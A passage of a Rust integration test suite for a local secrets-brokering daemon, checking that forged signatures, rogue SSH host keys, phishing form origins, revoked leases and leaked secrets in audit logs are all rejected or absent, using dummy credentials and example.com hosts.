    daemon.state().rebuild_runtime_bindings()?;
    let oauth_use_resp = http
        .get(format!("http://{rev_addr}/oauth-cap/echo"))
        .header("x-latch-lease", &tok_oauth)
        .header("Authorization", format!("Bearer {captured_at_ph}"))
        .send()
        .await?;
    assert_eq!(oauth_use_resp.status(), StatusCode::OK);
    let oauth_use_json: serde_json::Value = oauth_use_resp.json().await?;
    assert_eq!(oauth_use_json["auth_matches_captured_oauth"], true);

    // Enable global OAuth capture guard and prove unmatched token response fails closed with 502
    if let Ok(mut rt) = daemon.state().proxy_routing.write() {
        rt.global_oauth_capture_guard = true;
    }
    let unmatched_502 = http
        .get(format!("http://{rev_addr}/oauth-raw/unmatched-leak"))
        .header("x-latch-lease", &tok_unmatched)
        .send()
        .await?;
    assert_eq!(unmatched_502.status(), StatusCode::BAD_GATEWAY);
    if let Ok(mut rt) = daemon.state().proxy_routing.write() {
        rt.global_oauth_capture_guard = false;
    }

    // 15. S2: `ssh-mldsa44-ed25519` SSH agent signing with real cryptographic `session-bind@openssh.com`
    let mut ssh_client =
        SshAgentClient::connect(daemon.ssh_agent_socket_path().ok_or("listener disabled")?).await?;
    let idents = ssh_client.request_identities().await?;
    assert_eq!(idents.len(), 1);
    let (ssh_key_blob, ssh_comment) = idents.first().ok_or("missing ssh key")?;
    assert_eq!(ssh_comment, "oracle-pq-e2e");

    let ssh_session_id = b"ssh-session-id-xyz-001";
    let userauth =
        build_userauth_sign_payload(ssh_session_id, "alice", "ssh-connection", ssh_key_blob);

    // Denied without session-bind
    assert!(ssh_client.sign(ssh_key_blob, &userauth, 0).await.is_err());
    // Denied for SSHSIG (login-only key)
    assert!(
        ssh_client
            .sign(ssh_key_blob, b"SSHSIG\x00commit", 0)
            .await
            .is_err()
    );
    // Denied for forged session-bind signature!
    assert!(
        ssh_client
            .session_bind(&allowed_ssh_host_key, ssh_session_id, b"forged-sig", false)
            .await
            .is_err()
    );
    // Denied for rogue host key (valid signature, but host key not in allowlist; separate client since rebind is forbidden!)
    {
        let mut rogue_client =
            SshAgentClient::connect(daemon.ssh_agent_socket_path().ok_or("listener disabled")?)
                .await?;
        let rogue_sig =
            rogue_host_key.sign_ssh(ssh_session_id, latch_crypto::ssh_keys::RsaHashAlg::Sha512)?;
        rogue_client
            .session_bind(&rogue_ssh_host_key, ssh_session_id, &rogue_sig, false)
            .await?;
        assert!(rogue_client.sign(ssh_key_blob, &userauth, 0).await.is_err());
    }
    // Succeeds for allowlisted host key with valid host signature, and hybrid ML-DSA-44 + Ed25519 signature verifies!
    let allowed_sig =
        allowed_host_key.sign_ssh(ssh_session_id, latch_crypto::ssh_keys::RsaHashAlg::Sha512)?;
    ssh_client
        .session_bind(&allowed_ssh_host_key, ssh_session_id, &allowed_sig, false)
        .await?;
    let hybrid_sig = ssh_client.sign(ssh_key_blob, &userauth, 0).await?;
    bw.ssh_pub_key
        .verify_ssh_signature(&userauth, &hybrid_sig)?;

    // 16. Tier 2 signed capability approval + relay `elevation.sock` result check + thread-settle revocation
    let denied_before = http
        .post(format!("http://{rev_addr}/cf-write/echo"))
        .header("Authorization", format!("Bearer {TIER2_PLACEHOLDER}"))
        .send()
        .await?;
    assert_eq!(denied_before.status(), StatusCode::FORBIDDEN);

    let req_resp = rpc_agent(
        daemon.agent_socket_path(),
        "thread-tier2",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("cloudflare.dns.write")?,
            verb: CapVerb::Http,
            purpose: "update staging DNS record".to_owned(),
            host: None,
            methods: None,
            ttl_secs: Some(300),
            max_uses: Some(5),
        },
    )
    .await?;
    assert_eq!(req_resp.code, DecisionCode::NeedsApproval);
    let req_id = req_resp.request_id.ok_or("missing request_id")?;
    // S20: Request IDs are high-entropy random hex (`r_<32 hex chars>`)
    assert!(
        req_id.starts_with("r_") && req_id.len() >= 18,
        "expected random high-entropy request_id, got {req_id}"
    );

    // Wait for mock responder to sign with real P-256 key and latchd to verify & mint lease
    let wait_resp = rpc_agent(
        daemon.agent_socket_path(),
        "thread-tier2",
        AgentRequest::WaitApproval {
            request_id: req_id,
            timeout_secs: 10,
        },
    )
    .await?;
    assert_eq!(wait_resp.code, DecisionCode::Ok);
    let tier2_token = match wait_resp.payload {
        Some(AgentResponsePayload::LeaseGranted { lease, lease_token }) => {
            assert_eq!(
                lease.approved_by_key_id.as_deref(),
                Some(enrolled_key_id.as_str())
            );
            lease_token.ok_or("expected minted lease_token on Tier 2 approval")?
        }
        other => return Err(format!("expected LeaseGranted, got {other:?}").into()),
    };
    // S4: Confirm mock relay received `{"type":"result","outcome":"approved"}`!
    tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    assert_eq!(
        relay_outcomes.lock().map(|g| g.clone()).unwrap_or_default(),
        vec!["approved".to_owned()]
    );

    // Now the Tier 2 proxy request succeeds with its minted `x-latch-lease`!
    let allowed_after = http
        .post(format!("http://{rev_addr}/cf-write/echo"))
        .header("x-latch-lease", &tier2_token)
        .header("Authorization", format!("Bearer {TIER2_PLACEHOLDER}"))
        .send()
        .await?;
    assert_eq!(allowed_after.status(), StatusCode::OK);
    let t2_json: serde_json::Value = allowed_after.json().await?;
    assert_eq!(t2_json["auth_matches_tier2"], true);

    // Unsigned `session_revoke` revokes all leases for `thread-tier2` immediately AND returns `ok: true` (S23)!
    let rev_thread = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::SessionRevoke {
            session_id: "thread-tier2".to_owned(),
        },
    )
    .await?;
    assert_eq!(rev_thread.code, DecisionCode::Ok);
    assert!(rev_thread.ok, "S23: RevokeThread must include `ok: true`");
    assert_eq!(
        rev_thread
            .details
            .get("revoked_count")
            .and_then(serde_json::Value::as_u64),
        Some(1)
    );

    let denied_after_revoke = http
        .post(format!("http://{rev_addr}/cf-write/echo"))
        .header("x-latch-lease", &tier2_token)
        .header("Authorization", format!("Bearer {TIER2_PLACEHOLDER}"))
        .send()
        .await?;
    assert_eq!(denied_after_revoke.status(), StatusCode::FORBIDDEN);

    // Verify wrong-context signature (`unrelated-v1\0` instead of `latch-capability-v1\0`) is rejected!
    {
        let wrong_ctx_sig: DerSignature =
            enrolled_signing_key.sign(&signed_message(b"unrelated-v1\0", b"{}"));
        let bad_deliver = rpc_admin(
            daemon.admin_socket_path(),
            AdminRequest::DeliverApproval {
                request_id: "r_nonexistent".to_owned(),
                payload_b64url: b64::encode(b"{}"),
                response: ApprovalResponse {
                    key_id: enrolled_key_id.clone(),
                    alg: "es256-der".to_owned(),
                    signature: b64::encode(wrong_ctx_sig.as_bytes()),
                    webauthn: None,
                },
            },
        )
        .await?;
        assert_eq!(bad_deliver.code, DecisionCode::Denied);
    }

    // 17. Live onboarding activation without restart
    let pending_req = rpc_agent(
        daemon.agent_socket_path(),
        "thread-1",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("stripe.pending")?,
            verb: CapVerb::Http,
            purpose: "test pending".to_owned(),
            host: None,
            methods: None,
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    assert_eq!(pending_req.code, DecisionCode::NoCapability);
    assert!(
        pending_req
            .message
            .as_deref()
            .is_some_and(|m| m.contains("pending_onboarding"))
    );

    let onboard_resp = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::MarkOnboarded {
            cap_id: CapId::new("stripe.pending")?,
        },
    )
    .await?;
    assert_eq!(onboard_resp.code, DecisionCode::Ok);

    let active_req = rpc_agent(
        daemon.agent_socket_path(),
        "thread-1",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("stripe.pending")?,
            verb: CapVerb::Http,
            purpose: "now active".to_owned(),
            host: None,
            methods: None,
            ttl_secs: None,
            max_uses: None,
        },
    )
    .await?;
    assert_eq!(active_req.code, DecisionCode::Ok);

    // 18. `browser.sock`: `list_for_origin`, `resolve_fill`, `origin_mismatch`, `forbidden`, `sign_passkey`
    let list_resp: ListForOriginResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::ListForOrigin(ListForOriginRequest {
            rp_id: None,
            fields: Vec::new(),
            v: 1,
            id: "b-1".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            session_id: "thread-1".to_owned(),
        }),
    )
    .await?;
    assert!(list_resp.ok);
    assert_eq!(list_resp.items.len(), 1);
    assert_eq!(list_resp.items[0].item_id, "bw-console");
    assert!(list_resp.items[0].has_passkey);

    // Valid resolve_fill returns username, password, live 6-digit TOTP, and scrub_values
    let fill_ok: ResolveFillResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::ResolveFill(ResolveFillRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "b-2".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://console.example.com".to_owned(),
            item_id: "bw-console".to_owned(),
            fields: vec![
                "username".to_owned(),
                "password".to_owned(),
                "totp".to_owned(),
            ],
            purpose: "sign in to console".to_owned(),
            session_id: "thread-1".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: b64::encode(&[0x55u8; 32]),
        }),
    )
    .await?;
    match fill_ok {
        ResolveFillResponse::Ok(s) => {
            assert_eq!(
                s.values.username.as_deref(),
                Some("alice@console.example.com")
            );
            assert_eq!(s.values.password.as_deref(), Some("console-secret-pass-42"));
            assert_eq!(s.values.totp.as_deref().map(str::len), Some(6));
            assert!(s.scrub_values.iter().any(|v| v == "console-secret-pass-42"));
            assert!(
                !s.scrub_values
                    .iter()
                    .any(|v| v == "alice@console.example.com")
            );
            assert!(
                s.scrub_values
                    .contains(s.values.totp.as_ref().ok_or("missing TOTP")?)
            );
        }
        ResolveFillResponse::Err(e) => return Err(format!("expected ok fill, got {e:?}").into()),
    }

    // Mismatched form_action_origin MUST return `origin_mismatch`!
    let fill_mismatch: ResolveFillResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::ResolveFill(ResolveFillRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "b-3".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://phish.console.example.com".to_owned(),
            item_id: "bw-console".to_owned(),
            fields: vec!["password".to_owned()],
            purpose: "phishing form".to_owned(),
            session_id: "thread-1".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: b64::encode(&[0x56u8; 32]),
        }),
    )
    .await?;
    match fill_mismatch {
        ResolveFillResponse::Err(e) => assert_eq!(e.code, FillFailureCode::OriginMismatch),
        ResolveFillResponse::Ok(_) => return Err("phishing origin should fail".into()),
    }

    // Non-`browser_fillable` item MUST return `forbidden`!
    let fill_nonfillable: ResolveFillResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::ResolveFill(ResolveFillRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "b-4".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            form_action_origin: "https://console.example.com".to_owned(),
            item_id: "bw-nonfillable".to_owned(),
            fields: vec!["password".to_owned()],
            purpose: "attempt root".to_owned(),
            session_id: "thread-1".to_owned(),
            tab_id: "tab-1".to_owned(),
            nonce: b64::encode(&[0x57u8; 32]),
        }),
    )
    .await?;
    match fill_nonfillable {
        ResolveFillResponse::Err(e) => assert_eq!(e.code, FillFailureCode::Forbidden),
        ResolveFillResponse::Ok(_) => return Err("non-browser_fillable should fail".into()),
    }

    // `sign_passkey` returns a signed assertion for exact origin + rp_id
    let passkey_resp: SignPasskeyResponse = rpc_browser(
        daemon.browser_socket_path().ok_or("listener disabled")?,
        &BrowserRequest::SignPasskey(SignPasskeyRequest {
            vault_id: None,
            wait_timeout_secs: None,
            v: 1,
            id: "b-5".to_owned(),
            origin: "https://console.example.com".to_owned(),
            frame_origin: "https://console.example.com".to_owned(),
            allow_credential_ids_b64url: vec![],
            challenge_b64url: b64::encode(b"test challenge"),
            user_verification: "preferred".into(),
            rp_id: "console.example.com".to_owned(),
            item_id: "bw-console".to_owned(),
            purpose: "passkey login".to_owned(),
            session_id: "thread-1".to_owned(),
            nonce: b64::encode(&[0x58u8; 32]),
        }),
    )
    .await?;
    match passkey_resp {
        SignPasskeyResponse::Ok(pk) => {
            assert_eq!(pk.credential_id_b64url, b64::encode(b"credential"));
            assert_eq!(pk.rp_id, "console.example.com");
            assert_eq!(pk.sign_count, 0);
        }
        SignPasskeyResponse::Err(e) => {
            return Err(format!("expected ok passkey, got {e:?}").into());
        }
    }

    // 19. Audit hash-chain & external head anchor verification (via admin.sock AND offline)
    let audit_admin = rpc_admin(daemon.admin_socket_path(), AdminRequest::AuditVerify).await?;
    assert_eq!(audit_admin.code, DecisionCode::Ok);
    let entries = audit_admin
        .details
        .get("entries_verified")
        .and_then(serde_json::Value::as_u64)
        .unwrap_or(0);
    assert!(entries >= 10, "expected >=10 audit events, got {entries}");

    let offline_summary = AuditLedger::verify_chain(
        &tmp.path().join("audit.jsonl"),
        &tmp.path().join("audit.head"),
    )?;
    assert_eq!(offline_summary.entries_verified, entries);
    // Audit log must NEVER contain any raw secret!
    let raw_audit = std::fs::read_to_string(tmp.path().join("audit.jsonl"))?;
    assert!(!raw_audit.contains(REAL_API_SECRET));
    assert!(!raw_audit.contains(TIER2_SECRET));
    assert!(!raw_audit.contains("console-secret-pass-42"));
    assert!(!raw_audit.contains(AWS_SECRET_KEY));

    // Clean shutdown
    daemon.shutdown().await;
    let _ = bw.shutdown.send(());
    let _ = http_up_stop.send(());
    let _ = https_up_stop.send(());
    let _ = relay_stop.send(());
    Ok(())
}

#[tokio::test]
async fn review_r1_security_regressions() -> TestResult {
    let tmp = tempfile::tempdir()?;
    let sock_dir = tmp.path().join("run");
    let keys_dir = tmp.path().join("keys");
    std::fs::create_dir(&keys_dir)?;
    std::fs::set_permissions(&keys_dir, std::fs::Permissions::from_mode(0o755))?;

    // Enroll a real P-256 hardware key for manual DeliverApproval & replay/S3/S8/S9 tests
    let signing_key = SigningKey::random(&mut OsRng);
    let spki = signing_key.verifying_key().to_public_key_der()?;
    let enrolled_key_id = key_id(spki.as_bytes());
    let key_file = KeyFile {
        version: 1,
        key_id: enrolled_key_id.clone(),
        alg: "es256".to_owned(),
        public_key: b64::encode(spki.as_bytes()),
        label: "Regression Key".to_owned(),
        security_level: "strongbox".to_owned(),
        enrolled_at: "2026-12-11T00:00:00Z".to_owned(),
        attestation_summary: None,
        webauthn: None,
        synced: false,
        aaguid: None,
    };
    let kf_path = keys_dir.join(format!("{enrolled_key_id}.json"));
    std::fs::write(&kf_path, serde_json::to_vec(&key_file)?)?;
    std::fs::set_permissions(&kf_path, std::fs::Permissions::from_mode(0o644))?;

    // Spawn a mock upstream HTTP server
    let mut rng = OsRng;
    let dummy_rsa = RsaPrivateKey::new(&mut rng, 2048)?;
    let dummy_pub = RsaPublicKey::from(&dummy_rsa);
    let upstream_state = Arc::new(MockUpstreamState {
        oci_pub: dummy_pub.clone(),
        gh_pub: dummy_pub,
        gh_mint_calls: AtomicUsize::new(0),
        ts_exchange_calls: AtomicUsize::new(0),
    });
    let (http_up_addr, http_up_stop) = spawn_mock_http_upstream(upstream_state).await?;

    // Spawn a mock browser_cookie_socket that only decodes the typed `session.read_cookies` op (S14)
    let cookie_sock = tmp.path().join("browser-cookies.sock");
    let cookie_mode = Arc::new(AtomicUsize::new(0)); // 0 = valid, 1 = expired
    let cookie_mode_srv = Arc::clone(&cookie_mode);
    let cookie_listener = UnixListener::bind(&cookie_sock)?;
    let (cookie_stop, mut cookie_rx) = oneshot::channel::<()>();
    tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut cookie_rx => break,
                accepted = cookie_listener.accept() => {
                    let Ok((stream, _)) = accepted else { continue };
                    let mode = cookie_mode_srv.load(Ordering::SeqCst);
                    tokio::spawn(async move {
                        let (r, mut w) = stream.into_split();
                        let mut reader = BufReader::new(r);
                        let mut line = String::new();
                        if reader.read_line(&mut line).await.unwrap_or(0) == 0 {
                            return;
                        }
                        let Ok(BrowserRequest::ReadDomainCookies(req)) = decode_ndjson_line::<BrowserRequest>(&line) else {
                            return;
                        };
                        let resp = if mode == 0 {
                            CookieReadResponse::Ok(CookieReadSuccess {
                                v: 1,
                                id: req.id,
                                ok: true,
                                domain: req.domain.clone(),
                                cookies: vec![DomainCookie {
                                    name: "session_id".to_owned(),
                                    value: "real-brokered-cookie-999".to_owned(),
                                    domain: req.domain,
                                    path: "/".to_owned(),
                                    expires_at: Some(1_900_000_000),
                                    http_only: true,
                                    secure: true,
                                }],
                                earliest_expires_at: Some(1_900_000_000),
                            })
                        } else {
                            CookieReadResponse::Ok(CookieReadSuccess {
                                v: 1,
                                id: req.id,
                                ok: true,
                                domain: req.domain.clone(),
                                cookies: vec![DomainCookie {
                                    name: "session_id".to_owned(),
                                    value: "expired-cookie".to_owned(),
                                    domain: req.domain,
                                    path: "/".to_owned(),
                                    expires_at: Some(1_000),
                                    http_only: true,
                                    secure: true,
                                }],
                                earliest_expires_at: Some(1_000),
                            })
                        };
                        if let Ok(out) = encode_ndjson_line(&resp) {
                            let _ = w.write_all(out.as_bytes()).await;
                            let _ = w.flush().await;
                        }
                    });
                }
            }
        }
    });

    // S16: Verify `latch.toml` with plaintext `master_password` is rejected by `deny_unknown_fields`!
    let bad_toml = r#"
[bitwarden]
base_url = "https://vault.bitwarden.com"
master_password = "leaked-in-nix-store"
"#;
    assert!(
        toml::from_str::<DaemonConfig>(bad_toml).is_err(),
        "S16: latch.toml must reject plaintext master_password"
    );

    // Build capabilities for regression tests
    let mut cap_t2_methods = cap_base("s3.methods", CapVerb::Http, ApprovalTier::SignedApproval);
    cap_t2_methods.vault_item_id = Some("item-api".to_owned());
    cap_t2_methods.service_prefix = Some("s3".to_owned());
    cap_t2_methods.port = Some(http_up_addr.port());
    cap_t2_methods.auth_scheme = AuthScheme::PlaceholderSwap;
    cap_t2_methods.placeholder = Some(API_PLACEHOLDER.to_owned());
    cap_t2_methods.methods = vec!["GET".to_owned(), "POST".to_owned()];

    // S5: AWS S3 cap WITHOUT endpoint_override, pinned to s3.us-east-1.amazonaws.com!
    let mut cap_aws_pinned = cap_base("s5.aws.s3", CapVerb::Http, ApprovalTier::Auto);
    cap_aws_pinned.vault_item_id = Some("item-aws".to_owned());
    cap_aws_pinned.service_prefix = Some("aws-pin".to_owned());
    cap_aws_pinned.scheme = "https".to_owned();
    cap_aws_pinned.host = Some("s3.us-east-1.amazonaws.com".to_owned());
    cap_aws_pinned.auth_scheme = AuthScheme::AwsSigV4;
    cap_aws_pinned.aws_region = Some("us-east-1".to_owned());
    cap_aws_pinned.aws_service = Some("s3".to_owned());

    // S9 & S21: Tier 2 BrowserFill capability
    let mut cap_fill_t2 = cap_base(
        "s9.browser",
        CapVerb::BrowserFill,
        ApprovalTier::SignedApproval,
    );
    cap_fill_t2.vault_item_id = Some("item-console".to_owned());
    cap_fill_t2.browser_fillable = true;
    cap_fill_t2.host = None;
    cap_fill_t2.methods = Vec::new();

    // S10: BodyField JSON placeholder substitution capability
    let mut cap_body = cap_base("s10.body", CapVerb::Http, ApprovalTier::Auto);
    cap_body.vault_item_id = Some("item-api".to_owned());
    cap_body.service_prefix = Some("body".to_owned());
    cap_body.port = Some(http_up_addr.port());
    cap_body.auth_scheme = AuthScheme::PlaceholderSwap;
    cap_body.placeholder = Some("ph".to_owned()); // Much shorter than REAL_API_SECRET!
    cap_body.slot_body_field = Some("api_key".to_owned());

    // S14: Cookie-backed capability
    let mut cap_cookie = cap_base("s14.cookie", CapVerb::Http, ApprovalTier::Auto);
    cap_cookie.cookie_domain = Some("app.example.com".to_owned());
    cap_cookie.allowed_cookie_names = vec!["session_id".to_owned()];

    // S1: ExecInject capability (Auto)
    let mut cap_exec = cap_base("s1.exec", CapVerb::Exec, ApprovalTier::Auto);
    cap_exec.vault_item_id = Some("item-api".to_owned());
    cap_exec.env_var = Some("TEST_EXEC_VAR".to_owned());
    cap_exec.host = None;
    cap_exec.methods = Vec::new();

    // S28: ExecInject capability (SignedApproval — requires LeaseToken!)
    let mut cap_exec_t2 = cap_base("s28.exec", CapVerb::Exec, ApprovalTier::SignedApproval);
    cap_exec_t2.vault_item_id = Some("item-api".to_owned());
    cap_exec_t2.env_var = Some("TEST_EXEC_T2_VAR".to_owned());
    cap_exec_t2.host = None;
    cap_exec_t2.methods = Vec::new();

    // S25: Metadata echo route
    let mut cap_meta = cap_base("s25.meta", CapVerb::Http, ApprovalTier::Auto);
    cap_meta.vault_item_id = Some("item-api".to_owned());
    cap_meta.service_prefix = Some("meta".to_owned());
    cap_meta.port = Some(http_up_addr.port());

    // S27: No-signer Auto route on the same host (must NOT swap another cap's OAuth placeholder!)
    let mut cap_s27_none = cap_base("s27.nosigner", CapVerb::Http, ApprovalTier::Auto);
    cap_s27_none.service_prefix = Some("s27none".to_owned());
    cap_s27_none.port = Some(http_up_addr.port());
    cap_s27_none.auth_scheme = AuthScheme::None;

    let cfg = DaemonConfig {
        config_version: 2,
        vaults: vec![],
        approvers: vec![],
        daemon: DaemonSection {
            agent_socket: sock_dir.join("agent.sock"),
            browser_socket: Some(sock_dir.join("browser.sock")),
            admin_socket: sock_dir.join("admin.sock"),
            ssh_agent_socket: Some(sock_dir.join("ssh-agent.sock")),
            reverse_proxy_addr: Some("127.0.0.1:0".parse()?),
            forward_proxy_addr: Some("127.0.0.1:0".parse()?),
            vault_db_path: tmp.path().join("vault.sqlite"),
            audit_log_path: tmp.path().join("audit.jsonl"),
            audit_head_path: tmp.path().join("audit.head"),
            keys_dirs: vec![keys_dir],
            backup_dir: None,
            user: "alice".to_owned(),
            hostname: "workstation".to_owned(),
            machine_id: b64::encode(&[0x44u8; 32]),
            browser_cookie_socket: Some(cookie_sock),
            allow_synced_passkeys: false,
            allow_loopback_http: false,
            blocked_env_prefixes: latch_daemon::config::default_blocked_env_prefixes(),
            default_adhoc_route_tier: ApprovalTier::SignedApproval,
            default_inject_file_tier: ApprovalTier::SignedApproval,
            default_credential_helper_tier: ApprovalTier::SignedApproval,
            allow_non_root_keys_dir: true,
            allow_debugger_attach: true,
            allow_loopback_proxy_targets: true,
            strict_forward_proxy: true,
            global_oauth_capture_guard: false,
            allowlisted_tunnel_hosts: Vec::new(),
            agent_allowed_uids: Vec::new(),
            browser_allowed_uids: Vec::new(),
            admin_allowed_uids: Vec::new(),
            ssh_allowed_uids: vec![9999],
            agent_socket_group: None,
            agent_socket_mode: Some(0o600),
            ssh_socket_mode: Some(0o600),
            unseal_mode: None,
            age_se_identity_path: None,
            sealed_master_key_path: None,
            age_bin: None,
            profile: None,
            allow_vault_browser_fill: false,
            default_browser_fill_tier: ApprovalTier::SignedApproval,
            default_vault_exec_tier: ApprovalTier::SignedApproval,
            capture_exec_approval_tier: ApprovalTier::Auto,
            capture_save_approval_tier: ApprovalTier::Auto,
            generate_login_approval_tier: ApprovalTier::Auto,
            generate_alias_approval_tier: ApprovalTier::Auto,
            auto_sync_interval_secs: None,
        },
        vault: None,
        bitwarden: None,
        backup: None,
        alias_providers: Vec::new(),
        capabilities: vec![
            cap_t2_methods,
            cap_aws_pinned,
            cap_fill_t2,
            cap_body,
            cap_cookie,
            cap_exec,
            cap_exec_t2,
            cap_meta,
            cap_s27_none,
        ],
    };

    let unsealer = Arc::new(MemoryUnsealer::new(VaultMasterKey::generate()?));
    let daemon = LatchDaemon::start(cfg, None, Some(unsealer), Vec::new()).await?;
    let rev_addr = daemon.reverse_proxy_addr().ok_or("listener disabled")?;
    let http = reqwest::Client::builder()
        .redirect(reqwest::redirect::Policy::none())
        .build()?;

    // S19: Verify socket dir is `0700` and sockets are `0600`!
    assert_eq!(
        std::fs::metadata(&sock_dir)?.permissions().mode() & 0o777,
        0o700
    );
    assert_eq!(
        std::fs::metadata(daemon.agent_socket_path())?
            .permissions()
            .mode()
            & 0o777,
        0o600
    );
    assert_eq!(
        std::fs::metadata(daemon.ssh_agent_socket_path().ok_or("listener disabled")?)?
            .permissions()
            .mode()
            & 0o777,
        0o600
    );

    // S12: Verify `ssh_allowed_uids` blocks non-allowlisted peer UIDs!
    assert!(
        daemon
            .state()
            .is_peer_allowed(&latch_platform::PeerIdentity {
                uid: 9999,
                gid: 0,
                pid: Some(123),
                audit_token_bytes: None,
            })
    );
    assert!(
        !daemon
            .state()
            .is_peer_allowed(&latch_platform::PeerIdentity {
                uid: 8888,
                gid: 0,
                pid: Some(124),
                audit_token_bytes: None,
            })
    );

    // Populate vault items including metadata fields (S25)
    daemon
        .state()
        .store_vault_item(&latch_bitwarden::VaultItem {
            id: "item-api".to_owned(),
            cipher_type: 1,
            revision_date: "2026-12-11T00:00:00Z".to_owned(),
            organization_id: None,
            folder_id: None,
            collection_ids: vec!["col-agents".to_owned()],
            browser_fillable: false,
            name: "API Item".to_owned(),
            notes: None,
            login: Some(latch_bitwarden::DecryptedLogin {
                username: Some("api".to_owned()),
                password: Some(REAL_API_SECRET.to_owned()),
                totp: None,
                uris: Vec::new(),
                passkeys: Vec::new(),
            }),
            fields: vec![
                latch_bitwarden::DecryptedField {
                    name: "app_id".to_owned(),
                    value: "12345".to_owned(),
                    field_type: 0,
                },
                latch_bitwarden::DecryptedField {
                    name: "installation_id".to_owned(),
                    value: "99".to_owned(),
                    field_type: 0,
                },
                latch_bitwarden::DecryptedField {
                    name: "region".to_owned(),
                    value: "us-east-1".to_owned(),
                    field_type: 0,
                },
                latch_bitwarden::DecryptedField {
                    name: "oci_key_id".to_owned(),
                    value: OCI_KEY_ID.to_owned(),
                    field_type: 0,
                },
            ],
        })?;
    daemon
        .state()
        .store_vault_item(&latch_bitwarden::VaultItem {
            id: "item-aws".to_owned(),
            cipher_type: 1,
            revision_date: "2026-12-11T00:00:00Z".to_owned(),
            organization_id: None,
            folder_id: None,
            collection_ids: vec!["col-agents".to_owned()],
            browser_fillable: false,
            name: "AWS Item".to_owned(),
            notes: None,
            login: Some(latch_bitwarden::DecryptedLogin {
                username: Some(AWS_ACCESS_KEY.to_owned()),
                password: Some(AWS_SECRET_KEY.to_owned()),
                totp: None,
                uris: Vec::new(),
                passkeys: Vec::new(),
            }),
            fields: Vec::new(),
        })?;
    daemon
        .state()
        .store_vault_item(&latch_bitwarden::VaultItem {
            id: "item-console".to_owned(),
            cipher_type: 1,
            revision_date: "2026-12-11T00:00:00Z".to_owned(),
            organization_id: None,
            folder_id: None,
            collection_ids: vec!["col-agents".to_owned()],
            browser_fillable: true,
            name: "Console".to_owned(),
            notes: None,
            login: Some(latch_bitwarden::DecryptedLogin {
                username: Some("alice".to_owned()),
                password: Some("console-pass-99".to_owned()),
                totp: None,
                uris: vec![latch_bitwarden::DecryptedUri::domain_default(
                    "https://console.example.com",
                )],
                passkeys: vec![latch_bitwarden::DecryptedPasskey {
                    key_algorithm: Some("ECDSA".into()),
                    key_curve: Some("P-256".into()),
                    credential_id: "pk-cred-1".to_owned(),
                    rp_id: "console.example.com".to_owned(),
                    user_handle: "uh-1".to_owned(),
                    private_key_pkcs8: "pkcs8-1".to_owned(),
                    sign_count: 0,
                }],
            }),
            fields: Vec::new(),
        })?;

    // S1: Empty session_id rejected on run_open!
    let empty_exec = rpc_agent(
        daemon.agent_socket_path(),
        "",
        run_open_caps(vec![CapId::new("s1.exec")?], None),
    )
    .await?;
    assert_ne!(empty_exec.code, DecisionCode::Ok);

    // S28: A SignedApproval exec lease is bound to the issuing UID and session. Another session
    // can neither reuse it nor present its token.
    let exec_req = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-owner",
        AgentRequest::RequestApproval {
            cap_id: CapId::new("s28.exec")?,
            verb: CapVerb::Exec,
            purpose: "run signed exec".to_owned(),
            host: None,
            methods: None,
            ttl_secs: Some(60),
            max_uses: Some(2),
        },
    )
    .await?;
    assert_eq!(exec_req.code, DecisionCode::NeedsApproval);
    let exec_req_id = exec_req.request_id.clone().ok_or("missing s28 req id")?;
    let s28_payload = daemon
        .state()
        .pending_payload_bytes(&exec_req_id)
        .ok_or("missing s28 pending payload")?;
    let s28_sig: DerSignature =
        signing_key.sign(&signed_message(LATCH_CAPABILITY_CONTEXT, &s28_payload));
    let s28_deliver = rpc_admin(
        daemon.admin_socket_path(),
        AdminRequest::DeliverApproval {
            request_id: exec_req_id.clone(),
            payload_b64url: b64::encode(&s28_payload),
            response: ApprovalResponse {
                key_id: enrolled_key_id.clone(),
                alg: "es256-der".to_owned(),
                signature: b64::encode(s28_sig.as_bytes()),
                webauthn: None,
            },
        },
    )
    .await?;
    assert_eq!(s28_deliver.code, DecisionCode::Ok);
    let exec_wait = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-owner",
        AgentRequest::WaitApproval {
            request_id: exec_req_id,
            timeout_secs: 5,
        },
    )
    .await?;
    let Some(AgentResponsePayload::LeaseGranted {
        lease_token: Some(exec_tok),
        ..
    }) = exec_wait.payload
    else {
        return Err("expected LeaseGranted with token for s28".into());
    };
    let missing_token_stdin = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-owner",
        AgentRequest::RunOpen {
            cap_ids: vec![CapId::new("s28.exec")?],
            adhoc_routes: Vec::new(),
            mode: HttpRunMode::Auto,
            env_refs: Vec::new(),
            lease_token: None,
            wait_timeout_secs: None,
            capture_id: None,
            item_id: None,
            field: None,
            env_var: None,
            stdin: true,
            command: vec!["env".to_owned()],
            vault_id: None,
        },
    )
    .await?;
    assert_eq!(
        missing_token_stdin.code,
        DecisionCode::NeedsApproval,
        "S28: static stdin run_open without lease_token must fail even for the owner session"
    );
    let other_session = rpc_agent(
        daemon.agent_socket_path(),
        "thread-s28-other",
